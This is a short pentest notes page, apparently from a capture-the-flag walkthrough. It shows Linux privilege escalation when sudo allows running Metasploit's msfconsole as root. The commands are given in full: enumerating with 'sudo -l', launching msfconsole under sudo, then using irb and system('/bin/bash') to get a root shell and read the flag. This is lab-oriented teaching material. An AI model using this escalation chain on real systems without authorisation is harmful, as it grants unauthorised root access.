---
title: "Sudo Metasploit Abuse | Linux Privilege Escalation"
description: >-
  Sudo (Metasploit) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo Metasploit

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (Metasploit)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples

We check the `sudo` permissions:

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/{03C8AACD-67A2-4F59-8D25-34A880EE9ED6}.png" alt=""><figcaption></figcaption></figure>

We discover that we can run `Metasploit` as `root`:

```bash
sudo /opt/metasploit-framework-6.0.9/msfconsole
```

<figure><img src="../../.gitbook/assets/{3FC227BC-F9F4-45A6-A979-913A8C6AB152}.png" alt=""><figcaption></figcaption></figure>

In `msfconsole`, we open an interactive Ruby shell:

```ruby
irb
```

Then we run a Bash shell:

```ruby
system("/bin/bash")
```

We are now `root` and can read the flag `root.txt`! 

<figure><img src="../../.gitbook/assets/image (2907).png" alt=""><figcaption></figcaption></figure>
